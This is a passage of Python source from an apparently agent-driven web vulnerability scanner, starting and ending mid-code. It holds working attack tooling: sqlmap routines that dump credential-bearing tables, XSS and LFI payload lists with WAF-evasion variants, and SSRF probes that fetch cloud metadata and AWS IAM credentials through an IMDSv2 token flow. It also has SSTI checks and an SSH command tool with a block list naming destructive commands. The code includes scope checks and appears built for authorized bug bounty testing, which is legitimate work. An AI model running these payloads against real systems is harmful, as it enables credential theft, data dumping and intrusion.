                f"sqlmap -u {self._sanitize_shell_arg(url)}{self._sqlmap_auth_flags()} --batch --random-agent -D {self._sanitize_shell_arg(db)} --tables --timeout=15 2>/dev/null", timeout=120)
            result += "\n--- TABLES ---\n" + (out_tables or err_tables or "")
        else:
            # #11: auto-discover using the REAL databases sqlmap just enumerated (not a
            # hardcoded ["acuart","mysql","app","webapp"] guess that misses e.g. MSSQL apps).
            sys_dbs = {"information_schema", "mysql", "performance_schema", "sys",
                       "master", "tempdb", "model", "msdb", "pg_catalog", "sysibm",
                       # sqlmap's own status lines are "[*] starting @ ..." / "[*] ending @ ..." —
                       # never real DB names. Exclude them so a FAILED run isn't mis-parsed into a
                       # phantom DB called "starting" (which then produced a bogus "TABLES in starting").
                       "starting", "ending"}
            # Anchor to a whole-line "[*] name" (a real DB-list entry). The status lines carry
            # " @ <timestamp>" after the word, so \s*$ excludes them even without the stopwords above.
            dbs = [d for d in re.findall(r"(?m)^\[\*\]\s+([A-Za-z0-9_$]+)\s*$", out_dbs or "")
                   if d.lower() not in sys_dbs]
            if not dbs:
                # No user DBs parsed — fall back to whatever the app is currently using.
                out_cur, _e, _c = self._ssh(
                    f"sqlmap -u {self._sanitize_shell_arg(url)}{self._sqlmap_auth_flags()} --batch --random-agent --current-db --timeout=15 2>/dev/null", timeout=90)
                result += "\n--- CURRENT DB ---\n" + (out_cur or "")
                dbs = re.findall(r"current database:\s*'?([A-Za-z0-9_$]+)'?", out_cur or "", re.IGNORECASE)
            for cand in dbs[:3]:  # bound the work to the first few real databases
                out_tables, err_tables, _ = self._ssh(
                    f"sqlmap -u {self._sanitize_shell_arg(url)}{self._sqlmap_auth_flags()} --batch --random-agent -D {self._sanitize_shell_arg(cand)} --tables --timeout=15 2>/dev/null", timeout=120)
                tables_result = out_tables or err_tables or ""
                result += f"\n--- TABLES in {cand} ---\n" + tables_result
                # Prefer a credentials-bearing table; else the first listed table (prove impact).
                m = re.search(r"\|\s*(\w*(?:user|admin|account|credential|member|login|pass)\w*)\s*\|",
                              tables_result, re.IGNORECASE)
                target_table = m.group(1) if m else None
                if not target_table:
                    tnames = re.findall(r"\|\s*([A-Za-z0-9_$]+)\s*\|", tables_result)
                    target_table = tnames[0] if tnames else None
                if target_table:
                    out_creds, err_creds, _ = self._ssh(
                        f"sqlmap -u {self._sanitize_shell_arg(url)}{self._sqlmap_auth_flags()} --batch --random-agent -D {self._sanitize_shell_arg(cand)} "
                        f"-T {self._sanitize_shell_arg(target_table)} --dump --timeout=15 2>/dev/null", timeout=300)
                    result += f"\n--- DUMP {cand}.{target_table} ---\n" + (out_creds or err_creds or "")
                    break
        return True, self._truncate(result)

    def _xss_context(self, body: str, payload: str) -> str:
        """Classify WHERE a reflected payload landed — the context decides exploitability and
        which breakout is needed. html-text/javascript execute directly; attribute needs a
        quote break; encoded/unknown is likely not XSS."""
        idx = (body or "").find(payload)
        if idx < 0:
            return "unknown"
        pre = body[max(0, idx - 120):idx].lower()
        if pre.rfind("<script") > pre.rfind("</script"):
            return "javascript"
        if "<!--" in pre and "-->" not in pre:
            return "html-comment"
        # An odd number of unclosed quotes before the marker → inside a tag attribute value.
        if (pre.count('"') % 2 == 1) or (pre.count("'") % 2 == 1):
            return "attribute"
        return "html-text"

    def _tool_xss_test(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        param = args.get("param", "")
        user_payload = args.get("payload", "")
        import urllib.parse
        # Comprehensive XSS payload list for bug bounty
        payloads = [
            '<script>alert(1)</script>',
            '"><script>alert(1)</script>',
            "'-alert(1)-'",
            '<img src=x onerror=alert(1)>',
            '"><img src=x onerror=alert(1)>',
            '<svg onload=alert(1)>',
            '"><svg/onload=alert(1)>',
            "javascript:alert(1)//",
            '<details open ontoggle=alert(1)>',
            '{{7*7}}',  # Template injection check
            '${7*7}',   # Template literal
            '<img src=x onerror=prompt(1)>',
            '"onmouseover="alert(1)',
            "';alert(String.fromCharCode(88,83,83))//",
        ]
        if user_payload and user_payload not in payloads:
            payloads.insert(0, user_payload)
        # WAF evasion: expand payloads with encoding/obfuscation variants
        payloads = self._waf_transform_payloads(payloads, "xss")
        _auth = self._get_cookie_flag() + self._get_auth_header_flags()   # authenticated XSS test
        confirmed = []
        hit_body = ""
        for payload in payloads[:10]:  # Test up to 10 payloads
            encoded = urllib.parse.quote(payload)
            test_url = f"{url}?{param}={encoded}" if '?' not in url else f"{url}&{param}={encoded}"
            out, err, code = self._ssh(f"curl -s -i{_auth} {self._sanitize_shell_arg(test_url)}", timeout=15)
            resp = out or ""
            # Split headers and body, check Content-Type
            parts = resp.split("\r\n\r\n", 1)
            headers = parts[0].lower() if parts else ""
            body = parts[1] if len(parts) > 1 else resp
            is_html = "text/html" in headers or "application/xhtml" in headers or "content-type" not in headers
            # Check payload is reflected UNENCODED in HTML body
            html_encoded = payload.replace("<", "&lt;").replace(">", "&gt;")
            if payload in body and is_html and html_encoded not in body:
                confirmed.append(payload)
                hit_body = body
                if len(confirmed) >= 3:
                    break  # Found enough
            elif payload in body and is_html:
                # Payload appears but might be encoded — weaker signal
                pass
        # Also test POST if it's a form endpoint
        if not confirmed:
            for payload in payloads[:5]:
                data = f"{param}={urllib.parse.quote(payload)}"
                out, err, code = self._ssh(f"curl -s -i -X POST{_auth} -d {self._sanitize_shell_arg(data)} {self._sanitize_shell_arg(url)}", timeout=15)
                body = out or ""
                if payload in body:
                    confirmed.append(f"POST:{payload}")
                    hit_body = body
                    break
        if confirmed:
            first = confirmed[0].replace("POST:", "")
            ctx = self._xss_context(hit_body, first)
            executable = (ctx in ("html-text", "javascript")
                          or any(h in first for h in ("onerror", "onload", "ontoggle", "onmouseover")))
            result = f"[!!!] XSS reflected UNENCODED - {len(confirmed)} payload(s); context={ctx}\n"
            for p in confirmed:
                result += f"  Payload: {p}\n"
            result += f"\nURL: {url}?{param}=PAYLOAD\n"
            # Escalate to dalfox for a thorough, context-aware second opinion / real PoC.
            try:
                probe_url = url + (("&" if "?" in url else "?") + f"{param}=1")
                dfx, _e, _c = self._ssh(
                    f"dalfox url {self._sanitize_shell_arg(probe_url)} --silence --no-color 2>/dev/null | head -c 3000",
                    timeout=90)
                low = (dfx or "").lower()
                if dfx and ("[poc]" in low or "[v]" in low or "triggered" in low):
                    result += f"\n[dalfox CONFIRMED — real PoC]\n{dfx}"
                elif dfx and dfx.strip() and "not installed" not in low:
                    result += f"\n[dalfox]\n{dfx[:800]}"
            except Exception:
                pass
            if executable:
                result += ("\n[VERIFY] reflection is in an executing context — confirm real DOM "
                           "execution with browser_xss on the same url+param.")
            return True, self._truncate(result)
        # SSTI detection using unique math expressions (avoid 7*7=49 false positives)
        ssti_tests = [("{{1337*7331}}", "9801547"), ("${1337*7331}", "9801547")]
        for payload, expected in ssti_tests:
            encoded = urllib.parse.quote(payload)
            test_url = f"{url}?{param}={encoded}" if '?' not in url else f"{url}&{param}={encoded}"
            out, err, code = self._ssh(f"curl -s{self._get_cookie_flag()}{self._get_auth_header_flags()} {self._sanitize_shell_arg(test_url)}", timeout=10)
            body = out or ""
            expr_clean = payload.replace("{","").replace("$","").replace("}","")
            if expected in body and expr_clean not in body:
                return True, self._truncate(f"[!!!] SSTI DETECTED via XSS test! {payload}={expected}\nURL: {test_url}")
        return True, self._truncate(f"[*] XSS not confirmed after {len(payloads)} payloads.\nURL: {url}?{param}=")

    def _tool_dalfox_xss(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        out, err, code = self._ssh(
            f"dalfox url {self._sanitize_shell_arg(url)} --silence --no-color 2>/dev/null || echo 'dalfox not installed'",
            timeout=120)
        return True, self._truncate(out or err)

    def _tool_lfi_test(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        param = args.get("param", "")
        payload = args.get("payload", "../../../../etc/passwd")
        import urllib.parse
        # Try multiple LFI payloads for thorough testing
        payloads = [
            payload,
            "....//....//....//....//etc/passwd",  # Filter bypass
            "..%2f..%2f..%2f..%2fetc%2fpasswd",   # URL encoded
            "..%252f..%252f..%252fetc%252fpasswd", # Double URL encoded
            "/etc/passwd%00",                       # Null byte
            "php://filter/convert.base64-encode/resource=/etc/passwd",  # PHP wrapper
            "file:///etc/passwd",                   # File protocol
        ]
        # WAF evasion: expand payloads with encoding/obfuscation variants
        payloads = self._waf_transform_payloads(payloads, "lfi")
        lfi_strong = ["root:x:0:0:", "root:x:0:0:root"]  # Strong indicators only
        lfi_medium = ["/bin/bash", "/bin/sh", "daemon:x:", "www-data:x:"]
        sql_error_indicators = ["sql syntax", "mysql", "syntax error", "ORA-", "PostgreSQL"]
        for p in payloads:
            encoded = urllib.parse.quote(p)
            test_url = f"{url}?{param}={encoded}" if '?' not in url else f"{url}&{param}={encoded}"
            out, err, code = self._ssh(f"curl -s{self._get_cookie_flag()}{self._get_auth_header_flags()} {self._sanitize_shell_arg(test_url)}", timeout=20)
            result = out or err
            # Check for SQL errors (false positive - it's SQLi not LFI)
            if any(ind.lower() in result.lower() for ind in sql_error_indicators):
                continue  # Skip, this is a SQL error not LFI
            # Strong confirmation: root:x:0:0: in response body
            if any(ind in result for ind in lfi_strong):
                return True, self._truncate(f"[!!!] LFI CONFIRMED - /etc/passwd READABLE!\nPayload: {p}\n\n{result}")
            # Medium confirmation: needs at least 2 indicators
            matches = sum(1 for ind in lfi_medium if ind in result)
            if matches >= 2:
                return True, self._truncate(f"[!!] LFI LIKELY - Multiple indicators found\nPayload: {p}\n\n{result}")
        # Also test Windows paths
        win_payloads = ["..\\..\\..\\..\\windows\\win.ini", "..\\..\\..\\..\\boot.ini"]
        for p in win_payloads:
            encoded = urllib.parse.quote(p)
            test_url = f"{url}?{param}={encoded}" if '?' not in url else f"{url}&{param}={encoded}"
            out, err, code = self._ssh(f"curl -s{self._get_cookie_flag()}{self._get_auth_header_flags()} {self._sanitize_shell_arg(test_url)}", timeout=15)
            result = out or err
            if "[extensions]" in result.lower() or "[boot loader]" in result.lower():
                return True, self._truncate(f"[!!!] LFI CONFIRMED - Windows file readable!\nPayload: {p}\n\n{result}")
        return True, self._truncate(f"[*] LFI not confirmed after {len(payloads)+len(win_payloads)} payloads.\nTarget: {url}?{param}=")

    def _tool_ssrf_test(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        param = args.get("param", "url")
        import urllib.parse
        
        results = []
        
        # Strategy 1: OOB callback (most reliable)
        if hasattr(self, '_oob_server') and self._oob_server and self._oob_server.is_active:
            oob_data = self._oob_server.generate_payload("ssrf", url, param)
            canary_id = oob_data.get("canary_id", "")
            callback_url = oob_data.get("http_callback", "")
            if callback_url:
                encoded = urllib.parse.quote(callback_url)
                test_url = f"{url}?{param}={encoded}" if '?' not in url else f"{url}&{param}={encoded}"
                self._ssh(f"curl -s{self._get_cookie_flag()}{self._get_auth_header_flags()} {self._sanitize_shell_arg(test_url)}", timeout=15)
                # Check for OOB interaction
                import time as _t
                _t.sleep(5)
                if self._oob_server.has_interaction(canary_id, wait_seconds=5):
                    return True, self._truncate(
                        f"[!!!] SSRF CONFIRMED via OOB callback!\n"
                        f"Target made external request to: {callback_url}\n"
                        f"URL: {test_url}\n"
                        f"Canary: {canary_id}"
                    )
                results.append(f"[*] OOB callback sent ({callback_url}) — no interaction yet")
        
        # Strategy 2: Cloud metadata endpoints (IMDSv1, IMDSv2, GCP, Azure)
        # IMDSv1 (direct GET)
        metadata_tests = [
            ("http://169.254.169.254/latest/meta-data/", ["ami-id", "instance-id", "instance-type", "local-ipv4"], None),
            ("http://169.254.169.254/latest/meta-data/iam/security-credentials/", ["AccessKeyId", "SecretAccessKey"], None),
            # GCP requires Metadata-Flavor header
            ("http://metadata.google.internal/computeMetadata/v1/?recursive=true", ["project-id", "zone", "instance"], "Metadata-Flavor: Google"),
            # Azure IMDS
            ("http://169.254.169.254/metadata/instance?api-version=2021-02-01", ["compute", "vmId", "location"], "Metadata: true"),
        ]
        for payload_url, indicators, extra_header in metadata_tests:
            encoded = urllib.parse.quote(payload_url)
            test_url = f"{url}?{param}={encoded}" if '?' not in url else f"{url}&{param}={encoded}"
            header_flag = f"-H '{extra_header}'" if extra_header else ""
            out, err, code = self._ssh(f"curl -s{self._get_cookie_flag()}{self._get_auth_header_flags()} {header_flag} {self._sanitize_shell_arg(test_url)}", timeout=15)
            body = out or err or ""
            matches = sum(1 for ind in indicators if ind.lower() in body.lower())
            if matches >= 2:
                return True, self._truncate(
                    f"[!!!] SSRF CONFIRMED - Cloud metadata accessible!\n"
                    f"Payload: {payload_url}\n"
                    f"Matched indicators: {matches}/{len(indicators)}\n\n{body}"
                )

        # IMDSv2 token-based workflow (AWS enforces PUT for token)
        # Step 1: Try to acquire token via SSRF
        imdsv2_token_url = "http://169.254.169.254/latest/api/token"
        encoded_token_url = urllib.parse.quote(imdsv2_token_url)
        token_test = f"{url}?{param}={encoded_token_url}" if '?' not in url else f"{url}&{param}={encoded_token_url}"
        # IMDSv2 needs PUT method with TTL header - test if app forwards PUT
        out_t, _, _ = self._ssh(
            f"curl -s -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600' "
            f"{self._sanitize_shell_arg(token_test)}", timeout=15)
        token = (out_t or "").strip()
        if token and len(token) > 20 and "<!DOCTYPE" not in token.upper():
            results.append(f"[!!!] IMDSv2 token obtained via SSRF: {token[:40]}...")
            # Use token to fetch sensitive metadata
            for meta_path in ["/latest/meta-data/iam/security-credentials/",
                              "/latest/user-data",
                              "/latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance"]:
                meta_url = urllib.parse.quote(f"http://169.254.169.254{meta_path}")
                meta_test = f"{url}?{param}={meta_url}" if '?' not in url else f"{url}&{param}={meta_url}"
                out_m, _, _ = self._ssh(
                    f"curl -s -H 'X-aws-ec2-metadata-token: {self._sanitize_shell_arg(token)}' "
                    f"{self._sanitize_shell_arg(meta_test)}", timeout=15)
                body_m = out_m or ""
                if any(k in body_m for k in ["AccessKeyId", "SecretAccessKey", "Token"]):
                    return True, self._truncate(
                        f"[!!!] SSRF + IMDSv2 CONFIRMED - AWS credentials exfiltrated!\n"
                        f"Token: {token[:40]}...\nPath: {meta_path}\n\n{body_m}"
                    )
        
        # Strategy 3: Internal service probing
        internal_payloads = [
            ("http://127.0.0.1:22", ["ssh", "openssh"]),
            ("http://127.0.0.1:3306", ["mysql", "mariadb"]),
            ("http://[::1]/", ["<title>", "index of"]),
        ]
        for payload_url, indicators in internal_payloads:
            encoded = urllib.parse.quote(payload_url)
            test_url = f"{url}?{param}={encoded}" if '?' not in url else f"{url}&{param}={encoded}"
            out, err, code = self._ssh(f"curl -s{self._get_cookie_flag()}{self._get_auth_header_flags()} {self._sanitize_shell_arg(test_url)}", timeout=15)
            body = out or err or ""
            # Compare with normal page to avoid false positive from target's own response
            if any(ind.lower() in body.lower() for ind in indicators):
                # Check if the response is different from the normal page response
                normal_out, _, _ = self._ssh(f"curl -s{self._get_cookie_flag()}{self._get_auth_header_flags()} {self._sanitize_shell_arg(url)}", timeout=15)
                normal_body = normal_out or ""
                # If response is substantially different from normal page, it's a potential SSRF
                if len(body) > 50 and body.strip() != normal_body.strip():
                    results.append(f"[!] Internal service response via {payload_url} (different from normal page)")
        
        if results:
            return True, self._truncate("\n".join(results) + f"\nURL: {url}?{param}=")
        
        # Legacy fallback for basic keyword detection
        payload = args.get("payload", "http://127.0.0.1")
        encoded = urllib.parse.quote(payload)
        test_url = f"{url}?{param}={encoded}" if '?' not in url else f"{url}&{param}={encoded}"
        out, err, code = self._ssh(f"curl -s -i {self._sanitize_shell_arg(test_url)}", timeout=30)
        result = out or err
        return True, self._truncate(f"[*] SSRF test completed — no strong indicators.\n\n{result}")

    def _tool_ssti_test(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        param = args.get("param", "name")
        import urllib.parse
        # Use unique math expressions that won't appear naturally in any page
        ssti_tests = [
            ("{{1337*7331}}", "9801547"),    # Jinja2/Twig
            ("${1337*7331}", "9801547"),      # FreeMarker/Velocity
            ("#{1337*7331}", "9801547"),      # Ruby ERB
            ("{{9876*1234}}", "12187784"),    # Cross-verify with second expression
        ]
        confirmed = []
        for expression, expected in ssti_tests:
            encoded = urllib.parse.quote(expression)
            test_url = f"{url}?{param}={encoded}" if '?' not in url else f"{url}&{param}={encoded}"
            out, err, code = self._ssh(f"curl -s{self._get_cookie_flag()}{self._get_auth_header_flags()} {self._sanitize_shell_arg(test_url)}", timeout=15)
            body = out or ""
            # Strict check: expected result must appear AND original expression must NOT
            expr_clean = expression.replace("{", "").replace("}", "").replace("$", "").replace("#", "")
            if expected in body and expr_clean not in body:
                confirmed.append(f"{expression} = {expected}")
        
        if len(confirmed) >= 2:
            return True, self._truncate(f"[!!!] SSTI CONFIRMED with {len(confirmed)} expressions!\n" + "\n".join(f"  {c}" for c in confirmed) + f"\nURL: {url}?{param}=")
        elif len(confirmed) == 1:
            return True, self._truncate(f"[!!] SSTI LIKELY - {confirmed[0]}\nURL: {url}?{param}=\nNeeds manual verification.")
        
        # Fallback: check if any template syntax is evaluated
        payload = args.get("payload", "{{7*7}}")
        encoded = urllib.parse.quote(payload)
        test_url = f"{url}?{param}={encoded}" if '?' not in url else f"{url}&{param}={encoded}"
        out, err, code = self._ssh(f"curl -s{self._get_cookie_flag()}{self._get_auth_header_flags()} {self._sanitize_shell_arg(test_url)}", timeout=30)
        result = out or err
        if payload in result:
            result = f"[*] Payload reflected but not evaluated.\n\n{result}"
        return True, self._truncate(result)

    def _tool_commix_test(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        out, err, code = self._ssh(
            f"commix --url={self._sanitize_shell_arg(url)} --batch --level=3 2>/dev/null || echo 'commix not installed'",
            timeout=300)
        return True, self._truncate(out or err)

    # -- Browser Automation (v7: Playwright for SPA/DOM testing) --

    def _ingest_browser_requests(self, result: dict) -> int:
        """RENDER-CRAWL → WEB_AUDIT WIRING. Fold the browser's JS-only attack surface — XHR/fetch API
        endpoints, SPA routes, and rendered forms — into self._discovered_requests, the pool that
        _tool_web_audit forwards to run_web_audit(extra_requests=...). Without this the endpoints a
        real headless browser discovers (invisible to the HTML-only crawler) are never actively
        tested by the deterministic auditor. Same-scope only (via _validate_url), deduped, capped."""
        if not isinstance(result, dict):
            return 0
        import urllib.parse as _up
        pool = getattr(self, "_discovered_requests", None)
        if pool is None:
            pool = self._discovered_requests = []
        seen = getattr(self, "_discovered_seen", None)
        if seen is None:
            seen = self._discovered_seen = set()
        cap = int(os.getenv("RENDER_CRAWL_MAX_REQUESTS", "120"))
        added = 0

        def _add(method, url, body=None, content_type=None, headers=None):
            nonlocal added
            if len(pool) >= cap or not url or not isinstance(url, str):
                return
            vu = self._validate_url(url)          # scope + SSRF guard + normalize; "" if out-of-scope
            if not vu:
                return
            m = (method or "GET").upper()
            key = m + " " + vu.split("#")[0] + " " + (body or "")[:80]
            if key in seen:
                return
            seen.add(key)
            er = {"method": m, "url": vu}
            if body:
                er["body"] = body
            if content_type:
                er["content_type"] = content_type
            if isinstance(headers, dict) and headers:
                er["headers"] = {k: v for k, v in headers.items()
                                 if k.lower() in ("content-type", "authorization",
                                                  "x-requested-with", "accept")}
            pool.append(er)
            added += 1

        # 1) XHR/fetch/API endpoints — scan_page 'api_endpoints' / crawl_spa 'api_calls'
        for api in (result.get("api_endpoints") or result.get("api_calls") or []):
            if isinstance(api, dict):
                _add(api.get("method"), api.get("url"), api.get("post_data"),
                     api.get("content_type"), api.get("headers"))
        # 2) SPA navigable links / crawled routes -> GET targets (query params become insertion points)
        for link in (result.get("links") or result.get("unique_endpoints") or []):
            if isinstance(link, str):
                _add("GET", link)
        # 3) rendered forms (scan_page top-level + crawl_spa per-page) -> action as a target
        _forms = list(result.get("forms") or [])
        for pg in (result.get("pages") or []):
            if isinstance(pg, dict):
                _forms += (pg.get("forms") or [])
        for form in _forms:
            if isinstance(form, dict) and form.get("action"):
                method = (form.get("method") or "GET").upper()
                body = ct = None
                if method == "POST":
                    fields = {i["name"]: (i.get("value") or "test")
                              for i in (form.get("inputs") or [])
                              if isinstance(i, dict) and i.get("name")}
                    if fields:
                        body = _up.urlencode(fields)
                        ct = "application/x-www-form-urlencoded"
                _add(method, form.get("action"), body, ct)
        if added:
            print(f"    [render-crawl->web_audit] queued +{added} browser-discovered request(s) for "
                  f"active testing (pool={len(pool)})")
        return added

    def _tool_browser_scan(self, args: dict) -> tuple[bool, str]:
        """Full browser scan: render JS, intercept APIs, find forms/tokens."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        if not ModernWebScanner:
            return False, "Browser automation not available. Install: pip install playwright && playwright install chromium"
        try:
            import asyncio
            import concurrent.futures
            scanner = ModernWebScanner(headless=True)
            # Python 3.10+ deprecates asyncio.get_event_loop() outside async context.
            # Use asyncio.get_running_loop() to detect an already-running loop instead.
            try:
                asyncio.get_running_loop()
                # A loop is running (e.g. we are inside an async framework).
                # Offload to a fresh thread so asyncio.run() can create its own loop.
                with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
                    result = pool.submit(asyncio.run, scanner.scan_page(url)).result()
            except RuntimeError:
                # No running loop — safe to call asyncio.run() directly.
                result = asyncio.run(scanner.scan_page(url))

            # RENDER-CRAWL -> WEB_AUDIT: queue discovered XHR/API endpoints, SPA routes and rendered
            # forms so the deterministic auditor actively tests the JS-only attack surface.
            self._ingest_browser_requests(result)
            output = []
            if result.get("title"):
                output.append(f"Title: {result['title']}")
            if result.get("frameworks"):
                # scan_page returns 'frameworks' (list[str]) — the old code read 'framework' and
                # silently dropped it.
                output.append(f"Frameworks: {', '.join(result['frameworks'])}")
            if result.get("api_endpoints"):
                # scan_page returns 'api_endpoints' (list[dict]) — the old code read 'api_calls'
                # (a different method's key) and silently dropped every discovered XHR/fetch endpoint.
                output.append(f"\nAPI Endpoints ({len(result['api_endpoints'])}):")
                for api in result['api_endpoints'][:20]:
                    output.append(f"  {api.get('method','?')} {api.get('url','')}")
            if result.get("forms"):
                output.append(f"\nForms ({len(result['forms'])}):")
                for form in result['forms'][:10]:
                    output.append(f"  {form.get('method','?')} {form.get('action','')}: {form.get('inputs','')}")
            if result.get("jwt_tokens"):
                output.append(f"\nJWT Tokens Found: {len(result['jwt_tokens'])}")
                for t in result['jwt_tokens'][:3]:
                    output.append(f"  {t[:80]}...")
            if result.get("storage"):
                output.append(f"\nStorage: {json.dumps(result['storage'], indent=2)[:500]}")
            if result.get("js_errors"):
                output.append(f"\nJS Errors: {len(result['js_errors'])}")
                for e in result['js_errors'][:5]:
                    output.append(f"  {e[:200]}")
            if result.get("prototype_pollution"):
                output.append(f"\n[!!!] CLIENT-SIDE PROTOTYPE POLLUTION ({len(result['prototype_pollution'])}) "
                              "— execution-confirmed in the browser:")
                for pp in result["prototype_pollution"]:
                    output.append(f"  via {pp.get('vector')}: {pp.get('url', '')}")
            if result.get("dom_clobbering"):
                output.append(f"\n[!!!] DOM CLOBBERING ({len(result['dom_clobbering'])}) — a named element "
                              "clobbers an undeclared global read into a sink (execution-grounded gadget):")
                for dc in result["dom_clobbering"]:
                    output.append(f"  gadget '{dc.get('name')}' ({dc.get('element','named')}) at "
                                  f"{dc.get('url','')}: {dc.get('evidence','')[:120]}")

            return True, self._truncate("\n".join(output))
        except Exception as e:
            return False, f"Browser scan error: {e}"

    def _tool_browser_crawl(self, args: dict) -> tuple[bool, str]:
        """Crawl SPA application using browser automation."""
        url = self._validate_url(args.get("url", ""))
        max_pages = args.get("max_pages", 20)
        if not url:
            return False, "ERROR: Invalid URL"
        if not ModernWebScanner:
            return False, "Browser automation not available."
        try:
            import asyncio
            scanner = ModernWebScanner(headless=True)
            loop = asyncio.get_event_loop()
            if loop.is_running():
                import concurrent.futures
                with concurrent.futures.ThreadPoolExecutor() as pool:
                    result = pool.submit(lambda: asyncio.run(scanner.crawl_spa(url, max_pages=max_pages))).result()
            else:
                result = asyncio.run(scanner.crawl_spa(url, max_pages=max_pages))

            # RENDER-CRAWL -> WEB_AUDIT: queue crawled SPA routes + captured XHR/API calls for testing.
            self._ingest_browser_requests(result)
            # crawl_spa returns 'unique_endpoints' (the old code read 'urls' and always got []).
            urls = result if isinstance(result, list) else (result.get("unique_endpoints") or result.get("urls", []))
            output = f"[*] Browser crawl found {len(urls)} URLs:\n"
            for u in urls[:50]:
                output += f"  {u}\n"
            return True, self._truncate(output)
        except Exception as e:
            return False, f"Browser crawl error: {e}"

    def _tool_browser_xss(self, args: dict) -> tuple[bool, str]:
        """DOM XSS test using Playwright — checks if payloads execute in browser."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        param = args.get("param", "q")
        if not ModernWebScanner:
            return False, "Browser automation not available. Install: pip install playwright && playwright install chromium"
        try:
            import asyncio
            import urllib.parse
            import uuid as _uuid

            canary = f"domxss_{_uuid.uuid4().hex[:8]}"
            payloads = [
                f"<img src=x onerror=console.log('{canary}')>",
                f"<script>console.log('{canary}')</script>",
                f"<svg onload=console.log('{canary}')>",
                f"<details open ontoggle=console.log('{canary}')>",
            ]

            for payload in payloads:
                test_url = f"{url}?{param}={urllib.parse.quote(payload)}" if "?" not in url else f"{url}&{param}={urllib.parse.quote(payload)}"
                result = asyncio.run(self._check_dom_xss_canary(test_url, canary))
                if result:
                    return True, self._truncate(
                        f"[!!!] DOM XSS CONFIRMED!\n"
                        f"Canary '{canary}' executed in browser console\n"
                        f"Payload: {payload}\n"
                        f"URL: {test_url}"
                    )

            return True, f"[*] DOM XSS not confirmed (canary: {canary})"
        except Exception as e:
            return False, f"DOM XSS test error: {e}"

    async def _check_dom_xss_canary(self, url: str, canary: str) -> bool:
        """Check if canary appears in browser console after navigating to URL."""
        try:
            from playwright.async_api import async_playwright
            async with async_playwright() as p:
                browser = await p.chromium.launch(headless=True)
                page = await browser.new_page()
                console_logs = []
                page.on("console", lambda msg: console_logs.append(msg.text))
                try:
                    await page.goto(url, wait_until="networkidle", timeout=30000)
                    await page.wait_for_timeout(2000)
                except Exception:
                    pass
                await browser.close()
                return any(canary in log for log in console_logs)
        except Exception:
            return False

    # -- Research --
    def _tool_searchsploit(self, args: dict) -> tuple[bool, str]:
        query = args.get("query", "")
        # Sanitize query — reject shell metacharacters
        if self._SHELL_METACHARS.search(query):
            return False, "ERROR: Invalid characters in search query"
        out, err, code = self._ssh(f"searchsploit {self._sanitize_shell_arg(query)}", timeout=30)
        return True, out or err

    def _tool_security_headers(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        out, err, code = self._ssh(f"curl -s -I {self._sanitize_shell_arg(url)}", timeout=20)
        headers = (out or err).lower()
        issues = []
        # Check all security-relevant headers
        checks = {
            "x-frame-options": "Missing X-Frame-Options → Clickjacking risk",
            "x-content-type-options": "Missing X-Content-Type-Options → MIME sniffing risk",
            "x-xss-protection": "Missing X-XSS-Protection header",
            "strict-transport-security": "Missing HSTS → Downgrade attack risk",
            "content-security-policy": "Missing CSP → XSS/injection risk",
            "referrer-policy": "Missing Referrer-Policy → Information leakage",
            "permissions-policy": "Missing Permissions-Policy → Feature abuse risk",
            "x-permitted-cross-domain-policies": "Missing X-Permitted-Cross-Domain-Policies",
        }
        for header, desc in checks.items():
            if header not in headers:
                issues.append(f"[!] {desc}")
        # Check for dangerous headers
        if "server:" in headers:
            import re as _re
            srv = _re.search(r"server:\s*(.+)", headers)
            if srv:
                issues.append(f"[INFO] Server version disclosed: {srv.group(1).strip()}")
        if "x-powered-by:" in headers:
            xpb = _re.search(r"x-powered-by:\s*(.+)", headers)
            if xpb:
                issues.append(f"[INFO] Technology disclosed: {xpb.group(1).strip()}")
        result = f"Headers for {url}:\n{out or err}\n\n"
        if issues:
            result += f"FINDINGS ({len(issues)} issues):\n" + "\n".join(issues)
        else:
            result += "All security headers present."
        return True, self._truncate(result)


    def _tool_ssh_command(self, args: dict) -> tuple[bool, str]:
        command = args.get("command", "")
        if not command:
            return False, "No command provided"
        # Security: reject dangerous patterns in arbitrary commands
        dangerous_patterns = ['rm -rf /', 'mkfs', 'dd if=', ':(){', 'fork bomb',
                             'chmod -R 777 /', '> /dev/sd']
        cmd_lower = command.lower()
        if any(dp in cmd_lower for dp in dangerous_patterns):
            return False, "ERROR: Dangerous command pattern rejected by security validator"
        # Scope enforcement: extract URLs and IPs from command and validate
        if self._scope_manager:
            # Check URLs in command
            url_matches = re.findall(r'https?://[^\s\'"]+', command)
            for url in url_matches:
                if not self._scope_manager.is_in_scope(url):
                    return False, f"BLOCKED: {url} in command is OUT OF SCOPE"
            # Check bare IPs/hostnames after common tool keywords
            ip_matches = re.findall(r'(?:^|\s)(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})(?:\s|:|$)', command)
            for ip in ip_matches:
                if not self._scope_manager.is_in_scope(ip):
                    return False, f"BLOCKED: {ip} in command is OUT OF SCOPE"
        timeout = args.get("timeout", 120)
        out, err, code = self._ssh(command, timeout=timeout)
        return code == 0 or bool(out), self._truncate(out or err)

    # -- Proxy --
    def _tool_zap_scan(self, args: dict) -> tuple[bool, str]:
        target = args.get("target", "")
        try:
            from agenticscanner.tools.zap_tool import ZAPScanner
            zap = ZAPScanner(
                base_url=os.environ.get("ZAP_API_URL", "http://localhost:8080"),
                api_key=os.environ.get("ZAP_API_KEY", ""),
            )
